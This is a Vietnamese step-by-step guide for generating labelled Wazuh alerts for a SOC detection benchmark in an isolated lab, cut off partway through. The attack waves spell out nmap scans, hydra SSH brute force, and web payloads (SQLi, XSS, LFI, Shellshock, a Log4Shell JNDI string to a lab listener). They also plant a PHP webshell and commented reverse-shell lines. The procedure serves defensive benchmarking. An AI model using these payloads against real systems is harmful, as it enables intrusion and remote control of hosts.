# Hướng dẫn Tạo Bộ Dữ liệu Alert Chất lượng cho Benchmark (480–600 mẫu)

Tài liệu này hướng dẫn từng bước cách thu thập và sinh mới **~480–600 mẫu alert sạch, cân bằng (~50% `TRUE_POSITIVE` / ~50% `FALSE_POSITIVE`)** trên **đúng cấu hình Wazuh gốc của lab** (không chỉnh sửa `configs/wazuh/local_rules.xml` hay `ossec.conf` trên các máy nạn nhân), tạo khoảng thở dư dả để rà soát và chọn ra **250–300 mẫu chuẩn (`benchmark/data/dataset_v1_verified.jsonl`)** cho bài đối sánh 3 bên và luồng **AFC (`Alert → Finding → Case`)**.

> [!IMPORTANT]
> **Nguyên tắc cốt lõi:** Chạy từng khối lệnh ngắn trực tiếp trong terminal thật (Bash / PowerShell) — **không bọc toàn bộ vào một script tổng**. Điều này giữ cho `ParentImage`, `CommandLine` và chuỗi thời gian giống môi trường vận hành thực tế, tránh tạo dấu vết nhân tạo khiến AI Agent hoặc người phân loại mù đoán ra nhãn.

---

## Tổng quan phân bổ mục tiêu (480–600 mẫu thô → chọn 250–300 mẫu tinh)

| Nhóm dữ liệu | Nhãn | Mức Rule (`level`) | Nguồn chính | Mục tiêu số mẫu | Mục đích trong Benchmark |
| :--- | :---: | :---: | :--- | :---: | :--- |
| **1. FP nền** | `FALSE_POSITIVE` | `Lv.6–9` | Vớt log cũ (`dpkg`, `rootcheck`, `SCA/CIS`, `60602`) + Wave 1, Wave 3 | ~110–130 | Đo khả năng giảm báo nhầm nền so với Wazuh mặc định (`>= 6`). |
| **2. FP khó** | `FALSE_POSITIVE` | `Lv.10–15` | Wave 1 (`40112`, `5404`, `5551`, `2502`, `80710`), Wave 2 (`92213`, `92212`, `92207`, `92057`) | ~75–95 | Chứng minh AI Agent vượt trội so với Baseline siết ngưỡng cứng (`>= 10`). |
| **3. Bẫy Safety Gate** | `FALSE_POSITIVE` | `Lv.5–12` | Nằm xen trong Wave 1 (`/etc/hosts`, IP LAN) & Wave 2 (`C:\Program Files\`, IP nội bộ) | ~15–25 | Đo thực tế **Wrong Response Actions** và số lệnh nguy hiểm bị Safety Gate chặn. |
| **4. TP khó** | `TRUE_POSITIVE` | `Lv.5–9` | Wave 4 (`100101`, `100200` nhiều SID, `315xx`), Wave 5 (`5758`, `5706`, `80713`, FIM `554`/`550`), Wave 6 (`92203`, `92204`, `92073`, `92210`, `92302`) | ~140–175 | Chứng minh AI Agent không bỏ sót tấn công thật như Baseline `>= 10` (`FNR`). |
| **5. TP rõ** | `TRUE_POSITIVE` | `Lv.10–15` | Wave 5 (`5712`, `5763`, `5720`, `5551`, `40112`), Wave 6 (`92057`, `92018`, `92213`, `92207`, `92212`, `92301`) | ~100–135 | Kiểm tra độ chính xác phát hiện & chọn đúng hành động phản ứng endpoint/firewall. |
| **6. Chuỗi hỗn hợp (tùy chọn)** | Gắn tay từng dòng | Đa mức | Wave 7 (`mixed_afc_stream`) | ~30–40 | Kiểm thử luồng nối tiếp nhiều bước cho `--mode afc`. |

**Tổng ước tính:** ~470–600 mẫu thô (chưa tính các alert bị `tailers.py` tự lọc nhiễu).

---

## Mục 1 — Chuẩn bị trước khi chạy (Pre-flight & An toàn Lab)

### 1.1. Sơ đồ máy và địa chỉ IP trong Lab

| Máy / Thành phần | IP trong Lab | Agent ID | Ghi chú phục vụ sinh log |
| :--- | :--- | :---: | :--- |
| **SOC Server (Wazuh SIEM)** | `192.168.171.34` | `000` | Chạy `soc-siem` (giữ bật) và `soc-ai-agent` (tạm tắt khi sinh log). Dùng làm **đồng hồ chuẩn duy nhất** ghi mốc `START`/`END`. |
| **pfSense + Suricata IDS** | WAN `192.168.63.134`<br>Mgmt `192.168.171.2` | — | NAT vào `192.168.214.10`. Bắn `100101` (`Lv.7`) khi chặn gói và `100200` (`Lv.7`) khi Suricata bắt chữ ký. |
| **Kali Attacker (WAN)** | `192.168.63.x`<br>IP phụ: `192.168.63.199` | — | Nguồn tấn công Wave 4, 5, 7; IP phụ `.199` làm listener `nc` tách biệt cho Wave 6. |
| **Victim Linux (Ubuntu)** | `192.168.214.10` | `002` | Chạy DVWA (`:80`), Juice-Shop (`:3000`). FIM realtime: `/tmp`, `/var/tmp`, `/home`. Có `journald`, `dpkg.log`, `audit.log`, Docker JSON log. Staging mẫu tĩnh: `/opt/lab-staging/linux_payload.bin`. |
| **Victim Windows 10** | `192.168.45.10` / `.17`<br>(user: `victim2`) | `003` | Có `Sysmon/Operational`, `Security`, `System`, `Application`. FIM realtime: `Downloads`, `Desktop`, `Startup` + Registry ASEP. Staging mẫu tĩnh: `C:\LabStaging\wannacry.bin`, `C:\LabStaging\nc.exe`. |

### 1.2. Checklist bắt buộc trước Wave 1

1. **Tạm dừng `soc-ai-agent`** (tránh SOAR tự động chặn IP Kali hoặc cô lập Win10 làm đứt kịch bản):
   ```bash
   docker stop soc-ai-agent
   docker ps --format "table {{.Names}}\t{{.Status}}"
   ```
   *(Phải thấy `soc-siem` đang `Up` và `soc-ai-agent` đã dừng.)*

2. **Bật đủ 4 máy lab** (Kali, pfSense, Ubuntu `002`, Windows 10 `003`) và xác nhận Wazuh nhận đủ kết nối:
   ```bash
   docker exec soc-siem /var/ossec/bin/agent_control -l
   ```
   *(Cả `002 (victim-linux-server)` và `003 (victim-windows-10)` đều phải hiện **`Active`**.)*

3. **Chụp Snapshot sạch** cho Ubuntu `002` và Windows 10 `003`. Trên Windows 10 (trong mạng lab cô lập), bảo đảm Windows Defender đã loại trừ `C:\LabStaging` và `C:\Users\victim2\Downloads` để file tĩnh không bị xóa mất trước khi Wazuh FIM ghi log.

4. **Kiểm tra thư mục staging ngoài vùng FIM:**
   - Ubuntu `002`: `/opt/lab-staging/linux_payload.bin` (mẫu tĩnh, **không** `chmod +x`, **không** chạy).
   - Windows 10 `003`: `C:\LabStaging\wannacry.bin` (giữ đuôi `.bin`, **không** đổi sang `.exe`, **không** chạy) và `C:\LabStaging\nc.exe` (chỉ dùng nối về listener Kali `192.168.63.199`).

5. **Quy tắc ghi mốc thời gian bằng 1 đồng hồ duy nhất:**
   - `soc-siem` ghi trường `timestamp` theo UTC (`+0000`), trong khi máy chủ đang chạy múi giờ `+07:00`. Hàm `parse_timestamp()` trong `benchmark/common.py` tự chuẩn hóa mọi chuỗi ISO có offset múi giờ.
   - Vì vậy, **mọi mốc `START` và `END` đều phải lấy bằng `date -Iseconds` ngay trên SOC Server (`192.168.171.34`)**, ghi lại vào giấy note hoặc terminal:
     ```bash
     date -Iseconds
     ```
   - Giữa 2 Wave liên tiếp, **chờ 90–120 giây** để FIM/Sysmon/Wazuh đẩy hết log vào `alerts.json`, đảm bảo hai Wave không bị trộn giờ.

6. **An toàn bắt buộc với mẫu mã độc thật:**
   - Mọi mẫu thật (`linux_payload.bin`, `wannacry.bin`) chỉ được **sao chép tĩnh** (`cp` / `Copy-Item`), giữ nguyên đuôi `.bin`, **tuyệt đối không cấp quyền thực thi và không kích hoạt chạy**.

### 1.3. Các mẫu bị `agent/watchers/tailers.py` tự động bỏ qua (đừng mất công sinh)

`extract_alerts.py` tái sử dụng trực tiếp bộ lọc của `tailers.py`, nên các nhóm dưới đây sẽ tự bị loại khỏi dataset:
- IP nguồn/đích là `192.168.63.1`, địa chỉ broadcast (`.255`, `255.255.255.255`), multicast (`224.0.0.*`, `239.*`), loopback.
- Gói pfSense `filterlog` TCP ACK/RST không có cờ SYN, hoặc lưu lượng Wazuh port `1514`/`1515`.
- Cảnh báo lỗi decode nội bộ Suricata (`suricata applayer`, `suricata http`, `suricata stream`, `suricata tcp`, `suricata pkt`).
- Đường dẫn FIM bị bỏ qua: `/.cache/`, `.local/share/gvfs-metadata/`, `/tmp/gdk-pixbuf-glycin-tmp.`, `w32time\securetimelimits`, và file bị xóa (`rule 553` / `deleted`).
- Sysmon Windows Update (`92217`/`92219` trong `SoftwareDistribution\Download`) và tiến trình con từ Active Response (`92043`/`92044` dưới `SYSTEM`).

### 1.4. Quy tắc đặt tên trung tính (chống rò nhãn)

| ❌ Không dùng (lộ nhãn) | ✅ Nên dùng (trung tính, tự nhiên) |
| :--- | :--- |
| `benign_script.ps1`, `test_fp.exe`, `admin_ok.sh` | `sys_inventory.ps1`, `net_diag.exe`, `ops_backup.sh` |
| `attack_shell.php`, `fake_malware.exe`, `benchmark_tp.bin` | `upload_handler.php`, `svchost_upd.exe`, `kworker_cache.bin` |
| User `hacker`, `test_benign`, `fp_user` | User `ops_intern`, `svc_helpdesk`, `db_audit` |
| Thư mục `C:\Users\victim2\Downloads\benchmark_tp\` | Thư mục mặc định `Downloads`, `Desktop`, `Users\Public`, `$env:TEMP` |

---

## Mục 2 — Phần A: Vớt nhanh ~55–65 mẫu FP nền sạch từ log cũ

Log cũ trong `benchmark/data/` bị lặp nhiều ở `550`/`554`/`31101`, nhưng lại chứa sẵn một số rule nền sạch rất khó kích hoạt nhanh bằng tay (`rootcheck 510`, `SCA/CIS 19004/19011`, lỗi ứng dụng `60602`, chuỗi `dpkg`, `80710`, `5104`, `5901`, `5902`, `60110`). Vớt riêng nhóm này sẽ tiết kiệm ~15–20 phút mà vẫn đảm bảo chất lượng sạch.

Chạy ngay trên **SOC Server (`192.168.171.34`)** tại thư mục gốc repo `/home/oem/mini-soc-docker`:

```bash
python3 - <<'PY'
import json, os, sys
sys.path.insert(0, "/home/oem/mini-soc-docker")
from benchmark.extract_alerts import iter_raw_alerts, is_alert_eligible

KEEP_RULES = {"2902", "2903", "2904", "510", "80710", "5104", "19004", "19011", "5901", "5902", "60110", "60602"}
SRC_FILES = [
    "benchmark/data/alerts_27.json",
    "benchmark/data/alerts copy.json",
]
OUT_PATH = "benchmark/data/old_clean_fp_alerts.json"

seen_ids = set()
kept = 0
with open(OUT_PATH, "w", encoding="utf-8") as out:
    for path in SRC_FILES:
        if not os.path.exists(path):
            print(f"[SKIP] Không thấy {path}")
            continue
        for alert in iter_raw_alerts(path):
            aid = str(alert.get("id") or "")
            if aid and aid in seen_ids:
                continue
            ok, _, meta = is_alert_eligible(alert)
            if ok and meta and meta["rule_id"] in KEEP_RULES:
                if aid:
                    seen_ids.add(aid)
                out.write(json.dumps(alert, ensure_ascii=False) + "\n")
                kept += 1
print(f"[DONE] Đã lọc {kept} raw alert nền sạch vào {OUT_PATH}")
PY
```

Sau đó trích xuất ra file dataset chính (`--max-per-rule 10` để tránh dồn vào `510` hoặc `2904`):

```bash
python3 benchmark/extract_alerts.py \
  --input benchmark/data/old_clean_fp_alerts.json \
  --default-label FALSE_POSITIVE \
  --scenario benign_baseline_old \
  --max-per-rule 10 \
  --output benchmark/data/dataset_v1_raw.jsonl
```

*(Lưu ý: khi rà nhãn thủ công ở bước sau, hãy soi kỹ vài dòng `80710`, `5901`, `5902`, `60110` vớt từ `alerts_27.json` để chắc chắn chúng đúng là hoạt động quản trị/cài đặt cũ chứ không rơi đúng lúc bạn từng test tấn công.)*

---

## Mục 3 — Phần B: 7 Wave sinh log mới tách biệt khung giờ (~425–535 mẫu)

Ghi sẵn ra giấy note bảng mốc thời gian này và điền kết quả `date -Iseconds` của từng Wave:

| Wave | `--scenario` | Nhãn mặc định | `START` (SOC Server) | `END` (SOC Server) |
| :--- | :--- | :---: | :--- | :--- |
| Wave 1 | `benign_linux_admin` | `FALSE_POSITIVE` | `<START_W1>` | `<END_W1>` |
| Wave 2 | `benign_win_admin` | `FALSE_POSITIVE` | `<START_W2>` | `<END_W2>` |
| Wave 3 | `benign_net_web` | `FALSE_POSITIVE` | `<START_W3>` | `<END_W3>` |
| Wave 4 | `attack_net_web_kali` | `TRUE_POSITIVE` | `<START_W4>` | `<END_W4>` |
| Wave 5 | `attack_linux_ssh_fim` | `TRUE_POSITIVE` | `<START_W5>` | `<END_W5>` |
| Wave 6 | `attack_win_endpoint` | `TRUE_POSITIVE` | `<START_W6>` | `<END_W6>` |
| Wave 7 | `mixed_afc_stream` | *(tách riêng gắn tay)* | `<START_W7>` | `<END_W7>` |

---

### Wave 1 — FP Linux quản trị nội bộ + FP khó `Lv.10–12` + Bẫy Safety Gate Linux

- **Mục tiêu:** `FALSE_POSITIVE` · Ước tính **~65–80 mẫu**.
- **Rule kỳ vọng:** `2502` (Lv.10), `5551` (Lv.10), `5758` (Lv.8), `40112` (Lv.12), `5404` (Lv.10), `2902`/`2903`/`2904` (Lv.7), `5901`/`5902` (Lv.8), `554` (Lv.5), `550` (Lv.7 — gồm cả `/etc/hosts` làm bẫy Safety Gate), `80710` (Lv.10), `5104` (Lv.8).

**Bước 1 — Ghi mốc `START_W1` trên SOC Server:**
```bash
echo "START_W1=$(date -Iseconds)"
```

**Bước 2a — Trên SOC Server (`192.168.171.34`, IP LAN nội bộ) giả lập admin gõ nhầm mật khẩu SSH rồi đăng nhập đúng:**
```bash
# Thay <ubuntu_user> bằng user thật trên Victim Linux (vd: victim)
ssh -o PubkeyAuthentication=no -o NumberOfPasswordPrompts=3 <ubuntu_user>@192.168.214.10
# -> Cố ý gõ sai mật khẩu 3 lần liên tiếp để bị ngắt
ssh -o PubkeyAuthentication=no -o NumberOfPasswordPrompts=3 <ubuntu_user>@192.168.214.10
# -> Gõ sai 2 lần đầu, lần thứ 3 gõ ĐÚNG mật khẩu rồi đăng nhập vào
```
*(Lặp lại thêm 1 lần nữa nếu muốn chắc chắn nổ đủ chuỗi `2502`, `5551`, `5758`, `40112`.)*

**Bước 2b — Trên Ubuntu `002` (`192.168.214.10`), chạy lần lượt từng khối lệnh quản trị hợp lệ:**
```bash
# 1) Gõ sai sudo 3 lần rồi nhập đúng (Rule 5404 Lv.10)
sudo -k && sudo whoami
# (Cố ý gõ sai mật khẩu 3 lần để kích hoạt Rule 5404)
sudo whoami
```

```bash
# 2) Cài rồi gỡ gói nhẹ hợp lệ (Rule 2902 / 2903 / 2904 Lv.7)
sudo apt-get update -qq
sudo apt-get install -y jq tree
sudo apt-get remove -y tree
```

```bash
# 3) Tạo user/group bảo trì trung tính rồi dọn (Rule 5901 / 5902 Lv.8)
sudo groupadd ops_audit
sudo useradd -m -g ops_audit -s /bin/bash ops_intern
id ops_intern
sudo userdel -r ops_intern
sudo groupdel ops_audit
```

```bash
# 4) Bẫy Safety Gate Linux: thêm rồi gỡ 1 dòng comment vào /etc/hosts (Rule 550 Lv.7)
sudo cp /etc/hosts /tmp/hosts_backup.orig
echo "# lab-ntp-check 2026-12" | sudo tee -a /etc/hosts > /dev/null
sleep 5
sudo mv /tmp/hosts_backup.orig /etc/hosts
```

```bash
# 5) Thả file quản trị & binary hệ thống sạch (hash CIRCL) vào vùng FIM (Rule 554 Lv.5, 550 Lv.7)
cat <<'EOF' > /tmp/ops_backup.sh
#!/bin/sh
date -u > /tmp/last_backup_ts.txt
EOF
cat <<'EOF' > /tmp/disk_check.sh
#!/bin/sh
df -h / > /tmp/disk_report.txt
EOF
echo "hostname=$(hostname)" > "$HOME/inventory.txt"
cp /usr/bin/ls /tmp/ls_snapshot
cp /usr/bin/whoami /var/tmp/id_snapshot
sleep 5
echo "uptime_check=ok" >> "$HOME/inventory.txt"
echo "# appended note" >> /tmp/ops_backup.sh
```

```bash
# 6) Bật tcpdump chẩn đoán mạng nội bộ 5 giây rồi tự tắt (Rule 80710 Lv.10, 5104 Lv.8)
sudo timeout 5 tcpdump -i any -c 5 >/dev/null 2>&1 || true
```

**Bước 3 — Dọn dẹp, chờ đẩy log và ghi `END_W1`:**
```bash
# Trên Ubuntu 002
rm -f /tmp/ops_backup.sh /tmp/disk_check.sh /tmp/ls_snapshot /var/tmp/id_snapshot "$HOME/inventory.txt" /tmp/last_backup_ts.txt /tmp/disk_report.txt
# Chờ 90 giây trên SOC Server rồi ghi mốc END_W1
sleep 90 && echo "END_W1=$(date -Iseconds)"
```

---

### Wave 2 — FP Windows 10 hợp lệ + Trọng tâm FP khó `Lv.10–15` + Bẫy Safety Gate Windows

- **Mục tiêu:** `FALSE_POSITIVE` · Ước tính **~75–90 mẫu**.
- **Rule kỳ vọng:** `92213` (Lv.15), `92212` (Lv.14), `92207` (Lv.12), `92057` (Lv.12), `92201` (Lv.9), `92204` (Lv.9), `60110` (Lv.8), `92200` (Lv.6), `92203` (Lv.6), `92210` (Lv.6), `92006` (Lv.6), `554` (Lv.5), `550` (Lv.7).

**Bước 1 — Ghi mốc `START_W2` trên SOC Server:**
```bash
echo "START_W2=$(date -Iseconds)"
```

**Bước 2 — Mở 1 cửa sổ PowerShell (nên mở quyền Administrator cho mục tạo user và `C:\Program Files`) trên Windows 10 `003` (`victim2`), dán lần lượt từng khối:**

```powershell
# 1) Sao chép các binary hệ thống Microsoft sạch (chữ ký/hash sạch) vào Temp, Public, Downloads, Desktop
#    -> Kích hoạt FP khó: 92213 (Lv.15), 92207 (Lv.12), 92204 (Lv.9), 92203 (Lv.6), FIM 554 (Lv.5)
Copy-Item "C:\Windows\System32\whoami.exe"   "$env:TEMP\host_info.exe" -Force
Copy-Item "C:\Windows\System32\hostname.exe" "$env:TEMP\node_name.exe" -Force
Copy-Item "C:\Windows\System32\ipconfig.exe" "C:\Users\Public\net_diag.exe" -Force
Copy-Item "C:\Windows\System32\findstr.exe"  "C:\Users\victim2\Downloads\log_filter.exe" -Force
Copy-Item "C:\Windows\System32\sort.exe"     "C:\Users\victim2\Desktop\table_sort.exe" -Force
```

```powershell
# 2) Nested PowerShell -EncodedCommand với nội dung hoàn toàn lành tính
#    -> Kích hoạt FP khó: 92057 (Lv.12)
$cmd1 = "Get-Service | Select-Object -First 5 Name,Status"
$enc1 = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($cmd1))
powershell.exe -NoProfile -EncodedCommand $enc1

$cmd2 = "Get-ComputerInfo | Select-Object CsName,OsName"
$enc2 = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($cmd2))
powershell.exe -NoProfile -EncodedCommand $enc2

$cmd3 = "Get-Process | Sort-Object CPU -Descending | Select-Object -First 5 Name,Id"
$enc3 = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($cmd3))
powershell.exe -NoProfile -EncodedCommand $enc3
```

```powershell
# 3) PowerShell biên dịch class nhỏ vô hại bằng csc.exe (khớp đúng điều kiện Rule 92006 Lv.6)
powershell.exe -ExecutionPolicy Bypass -Command "Add-Type -TypeDefinition 'public class SysPing { public static int Ok(){ return 1; } }'; [SysPing]::Ok()"
```

```powershell
# 4) Tạo script bảo trì sạch (.ps1 / .bat) trong Temp & Downloads (Rule 92200 Lv.6, 92201 Lv.9, 92203 Lv.6, 554 Lv.5)
"Get-Date; hostname" | Set-Content -Path "$env:TEMP\sys_inventory.ps1" -Encoding UTF8
"Get-NetIPAddress -AddressFamily IPv4 | Select-Object InterfaceAlias,IPAddress" | Set-Content -Path "C:\Users\victim2\Downloads\net_summary.ps1" -Encoding UTF8
"@echo off`r`necho healthcheck ok" | Set-Content -Path "C:\Users\victim2\Desktop\healthcheck.bat" -Encoding ASCII
Start-Sleep -Seconds 3
"Write-Output 'done'" | Add-Content -Path "C:\Users\victim2\Downloads\net_summary.ps1"
```

```powershell
# 5) Nén file báo cáo text hợp lệ vào C:\Users\Public (Rule 92210 Lv.6 & 92212 Lv.14)
"daily_status=ok`r`nchecked_at=$(Get-Date -Format o)" | Set-Content -Path "$env:TEMP\ops_notes.txt" -Encoding UTF8
Compress-Archive -Path "$env:TEMP\ops_notes.txt" -DestinationPath "C:\Users\Public\sys_report_q4.zip" -Force
```

```powershell
# 6) Thao tác tài khoản nội bộ (Rule 60110 Lv.8)
net user svc_helpdesk "LabPass!2026" /add /comment:"Support readout account"
net user svc_helpdesk /comment:"Support readout account v2"
Start-Sleep -Seconds 3
net user svc_helpdesk /delete
```

```powershell
# 7) Bẫy Safety Gate Windows (cần quyền Admin): thao tác file text sạch dưới C:\Program Files\
New-Item -ItemType Directory -Path "C:\Program Files\LabInventory" -Force | Out-Null
"version=1.0" | Set-Content -Path "C:\Program Files\LabInventory\release.txt" -Encoding UTF8
Start-Sleep -Seconds 3
Remove-Item -Path "C:\Program Files\LabInventory" -Recurse -Force
```

**Bước 3 — Dọn file tạm, chờ đẩy log và ghi `END_W2`:**
```powershell
# Trên Windows 10 003
Remove-Item "$env:TEMP\host_info.exe","$env:TEMP\node_name.exe","$env:TEMP\sys_inventory.ps1","$env:TEMP\ops_notes.txt" -Force -ErrorAction SilentlyContinue
Remove-Item "C:\Users\Public\net_diag.exe","C:\Users\Public\sys_report_q4.zip" -Force -ErrorAction SilentlyContinue
Remove-Item "C:\Users\victim2\Downloads\log_filter.exe","C:\Users\victim2\Downloads\net_summary.ps1","C:\Users\victim2\Desktop\table_sort.exe","C:\Users\victim2\Desktop\healthcheck.bat" -Force -ErrorAction SilentlyContinue
```
```bash
# Chờ 90 giây trên SOC Server rồi ghi mốc END_W2
sleep 90 && echo "END_W2=$(date -Iseconds)"
```

---

### Wave 3 — FP Mạng & Web hợp lệ

- **Mục tiêu:** `FALSE_POSITIVE` · Ước tính **~40–55 mẫu**.
- **Rule kỳ vọng:** `31101` (Lv.5 — lỗi 400/404 vô tình khi dùng trình duyệt/API), `100200` (Lv.7 — nếu Suricata bắt policy/info từ APT hoặc User-Agent hợp lệ), `100101` (Lv.7 — vài gói vô hại chạm cổng đóng từ IP sạch, không phải quét hàng loạt).

**Bước 1 — Ghi mốc `START_W3` trên SOC Server:**
```bash
echo "START_W3=$(date -Iseconds)"
```

**Bước 2 — Từ máy LAN nội bộ (SOC Server `192.168.171.34` hoặc Win10 `003`), gửi truy cập Web hợp lệ:**
```bash
# Duyệt bình thường DVWA & Juice-Shop bằng User-Agent trình duyệt phổ thông
UA="Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/128.0 Safari/537.36"
curl -sS -o /dev/null -A "$UA" "http://192.168.214.10/login.php" || true
curl -sS -o /dev/null -A "$UA" "http://192.168.214.10:3000/" || true
curl -sS -o /dev/null -A "$UA" "http://192.168.214.10:3000/rest/products/search?q=apple" || true
curl -sS -o /dev/null -A "$UA" "http://192.168.214.10:3000/rest/products/search?q=orange" || true
curl -sS -o /dev/null -A "$UA" "http://192.168.214.10:3000/rest/products/search?q=juice" || true
curl -sS -o /dev/null -A "$UA" "http://192.168.214.10/favicon.ico" || true

# Vài request HTTP 400/404 vô tình do sai cú pháp client hoặc gõ nhầm URL
for p in /about /docs/help /status /static/logo.png /api/health /robots.txt; do
  curl -sS -o /dev/null -A "$UA" "http://192.168.214.10$p" || true
  curl -sS -o /dev/null -A "$UA" "http://192.168.214.10:3000$p" || true
done

# Gửi 2-3 kết nối đơn lẻ tới cổng đóng qua pfSense từ IP sạch (vd: cấu hình sai port proxy)
curl -sS -m 2 "http://192.168.63.134:8081/" >/dev/null 2>&1 || true
curl -sS -m 2 "http://192.168.63.134:8443/" >/dev/null 2>&1 || true
curl -sS -m 2 "http://192.168.63.134:9000/" >/dev/null 2>&1 || true
```

*(Trên Ubuntu `002`, có thể chạy thêm `sudo apt-get update -qq` để sinh thêm rule policy Suricata `2013504` nếu máy có Internet qua pfSense.)*

**Bước 3 — Chờ 90 giây trên SOC Server rồi ghi `END_W3`:**
```bash
sleep 90 && echo "END_W3=$(date -Iseconds)"
```

---

### Wave 4 — TP Mạng & Web từ Kali WAN (Trọng tâm TP khó `Lv.5–9`)

- **Mục tiêu:** `TRUE_POSITIVE` · Ước tính **~90–115 mẫu**.
- **Rule kỳ vọng:** `100101` (Lv.7), **nhiều SID khác nhau của `100200` (Lv.7)** (`ET SCAN`, `Nikto`, `sqlmap`, `SQLi`, `XSS`, `LFI`, `CMDi`, `Shellshock`, `Log4Shell`, `PHPMyAdmin`...), `31508`/`31514`/`31515`/`31516`/`31533` (Lv.6–10).

**Bước 1 — Ghi mốc `START_W4` trên SOC Server:**
```bash
echo "START_W4=$(date -Iseconds)"
```

**Bước 2 — Trên Kali (`192.168.63.x`), bắn vào pfSense WAN `192.168.63.134`:**
```bash
TARGET="192.168.63.134"

# 1) Quét cổng Nmap nhiều kỹ thuật (Rule 100101 Lv.7 + 100200 ET SCAN)
sudo nmap -n -sS -Pn -T4 -p 1-200 --scan-delay 40ms "$TARGET"
sleep 5
sudo nmap -n -sV -Pn -p 22,80,443,3000,8080 --max-retries 1 "$TARGET"
sleep 5
sudo nmap -n -sU -Pn -p 53,123,161 --max-retries 1 "$TARGET"
```

```bash
# 2) Chuỗi 14 biến thể Web Attack khác chữ ký SID vào DVWA (:80) và Juice-Shop (:3000)
TARGET="192.168.63.134"
curl -sS -m 3 -o /dev/null -A "Mozilla/5.00 (Nikto/2.1.6)" "http://$TARGET/login.php" || true
curl -sS -m 3 -o /dev/null -A "sqlmap/1.7" "http://$TARGET:3000/rest/products/search?q=%27%20OR%201%3D1--" || true
curl -sS -m 3 -o /dev/null -A "Gobuster/3.6" "http://$TARGET/admin/" || true
curl -sS -m 3 -o /dev/null -A "DirBuster-1.0-RC1" "http://$TARGET/backup.zip" || true
curl -sS -m 3 -o /dev/null "http://$TARGET:3000/rest/products/search?q=%27))%20UNION%20SELECT%20null,email,password%20FROM%20Users--" || true
curl -sS -m 3 -o /dev/null "http://$TARGET/vulnerabilities/sqli/?id=1%27%20AND%20SLEEP(1)--&Submit=Submit" || true
curl -sS -m 3 -o /dev/null "http://$TARGET/vulnerabilities/xss_r/?name=%3Cscript%3Ealert(1)%3C/script%3E" || true
curl -sS -m 3 -o /dev/null "http://$TARGET/vulnerabilities/fi/?page=../../../../etc/passwd" || true
curl -sS -m 3 -o /dev/null "http://$TARGET/?cmd=id%3Bcat%20/etc/passwd" || true
curl -sS -m 3 -o /dev/null -A "() { :; }; /bin/bash -c 'echo probe'" "http://$TARGET/cgi-bin/status" || true
curl -sS -m 3 -o /dev/null -H 'X-Api-Version: ${jndi:ldap://192.168.63.199:1389/a}' "http://$TARGET:3000/" || true
curl -sS -m 3 -o /dev/null "http://$TARGET/phpmyadmin/setup.php" || true
curl -sS -m 3 -o /dev/null "http://$TARGET/wp-login.php" || true
curl -sS -m 3 -o /dev/null "http://$TARGET/shell.php?cmd=whoami" || true
curl -sS -m 3 -o /dev/null "http://$TARGET/..%2f..%2f..%2fetc%2fshadow" || true
```

```bash
# 3) Burst POST nhẹ vào form login để chạm Rule 31533 (Lv.10) nếu Apache/DVWA log vào Docker JSON
TARGET="192.168.63.134"
for i in $(seq 1 18); do
  curl -sS -m 2 -o /dev/null -X POST -d "username=admin&password=wrong$i&Login=Login" "http://$TARGET/login.php" || true
done
```

**Bước 3 — Chờ 90 giây trên SOC Server rồi ghi `END_W4`:**
```bash
sleep 90 && echo "END_W4=$(date -Iseconds)"
```

---

### Wave 5 — TP SSH Brute-force & Thả tĩnh mã độc trên Ubuntu `002`

- **Mục tiêu:** `TRUE_POSITIVE` · Ước tính **~50–65 mẫu**.
- **Rule kỳ vọng:** `5712` (Lv.10), `5763` (Lv.10), `5720` (Lv.10), `5758` (Lv.8), `5706`/`5731` (Lv.6), `5551` (Lv.10), `2502` (Lv.10), `40112` (Lv.12), `80713` (Lv.7), FIM `554` (Lv.5) & `550` (Lv.7).

**Bước 1 — Ghi mốc `START_W5` trên SOC Server:**
```bash
echo "START_W5=$(date -Iseconds)"
```

**Bước 2a — Trên Kali (`192.168.63.x`), brute-force SSH (thay `<SSH_TARGET>` bằng `192.168.63.134` nếu pfSense có NAT port 22, hoặc `192.168.214.10` nếu route thẳng):**
```bash
SSH_TARGET="192.168.63.134"

# Danh sách user không tồn tại + mật khẩu ngắn (chạy nhanh ~20-30s)
printf "admin\noracle\npostgres\nftpuser\nsupport\n" > /tmp/u_list.txt
printf "123456\npassword\nadmin123\nqwerty\nroot2026\n" > /tmp/p_list.txt

hydra -L /tmp/u_list.txt -P /tmp/p_list.txt "ssh://$SSH_TARGET" -t 4 -f -V || true
sleep 5
# Brute-force tiếp đúng user thật trên Ubuntu (thay <ubuntu_user>) rồi đăng nhập thành công 1 lần (Rule 40112 Lv.12)
hydra -l <ubuntu_user> -P /tmp/p_list.txt "ssh://$SSH_TARGET" -t 2 -V || true
rm -f /tmp/u_list.txt /tmp/p_list.txt

# Đăng nhập thành công ngay sau chuỗi fail (giả lập brute-force thành công)
ssh -o PubkeyAuthentication=no "<ubuntu_user>@$SSH_TARGET" "whoami; exit"
```

**Bước 2b — Trên Ubuntu `002`, thả tĩnh mã độc & webshell (TUYỆT ĐỐI KHÔNG CHẠY):**
```bash
# 1) Thả tĩnh mẫu Linux thật (KHÔNG chmod +x, KHÔNG chạy!)
cp /opt/lab-staging/linux_payload.bin /tmp/kworker_cache.bin

# 2) Thả chuỗi chuẩn EICAR (vô hại, hash bị TI đánh giá MALICIOUS) vào /tmp và /var/tmp
EICAR_PART1='X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-'
EICAR_PART2='STANDARD-ANTIVIRUS-TEST-FILE!$H+H*'
printf '%s%s' "$EICAR_PART1" "$EICAR_PART2" > /tmp/mail_queue.dat
printf '%s%s\n' "$EICAR_PART1" "$EICAR_PART2" > /var/tmp/cron_sync.dat

# 3) Thả tĩnh 3 biến thể webshell PHP / script reverse-shell (khác hash, chỉ ghi văn bản, KHÔNG thực thi)
cat <<'EOF' > /tmp/upload_handler.php
<?php if(isset($_REQUEST['c'])){ system($_REQUEST['c']); } ?>
EOF

cat <<'EOF' > /var/tmp/net_sync.sh
#!/bin/sh
echo "static sample only"
# bash -i >& /dev/tcp/192.168.63.199/4444 0>&1
EOF
chmod +x /var/tmp/net_sync.sh   # Kích hoạt Auditd 80713 (Lv.7), KHÔNG chạy file!

cat <<'EOF' > "$HOME/session_helper.py"
# static webshell / socket sample (do not run)
import socket, os
# s = socket.create_connection(("192.168.63.199", 4444))
EOF
```

**Bước 3 — Dọn file tĩnh, chờ đẩy log và ghi `END_W5`:**
```bash
